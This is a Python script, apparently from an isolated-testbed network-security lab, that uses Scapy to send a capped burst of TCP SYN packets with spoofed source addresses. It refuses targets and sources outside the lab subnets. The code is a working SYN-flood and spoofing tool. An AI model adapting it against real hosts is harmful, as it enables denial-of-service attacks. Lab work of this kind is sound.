#!/usr/bin/env python3
"""R3 : rafale de SYN BORNEE vers un hote du banc isole, sources usurpees
choisies parmi des adresses inexistantes du banc (jamais publiques).

Execute DANS hostA (docker exec), exemple :
  python3 r3_synflood.py 192.168.60.5 23 1500 10.9.0. 100 250
"""
import random
import sys
import time

from scapy.all import IP, TCP, send

dst, dport, count = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
prefix, lo, hi = sys.argv[4], int(sys.argv[5]), int(sys.argv[6])

if not (dst.startswith("192.168.60.") or dst.startswith("10.9.0.")):
    sys.exit("Refus : la cible doit etre un hote du banc (10.9.0.0/24 ou 192.168.60.0/24)")
if prefix != "10.9.0." or not (2 <= lo <= hi <= 254) or lo <= 11 <= hi or lo <= 5 <= hi:
    sys.exit("Refus : sources limitees a des adresses inexistantes de 10.9.0.0/24")
count = min(count, 2000)  # borne dure

pkts = [IP(src=f"{prefix}{random.randint(lo, hi)}", dst=dst)
        / TCP(sport=random.randint(1024, 65535), dport=dport, flags="S",
              seq=random.randint(0, 2**32 - 1))
        for _ in range(count)]
t0 = time.time()
send(pkts, verbose=False)
print(f"{count} SYN envoyes vers {dst}:{dport} en {time.time() - t0:.2f} s")
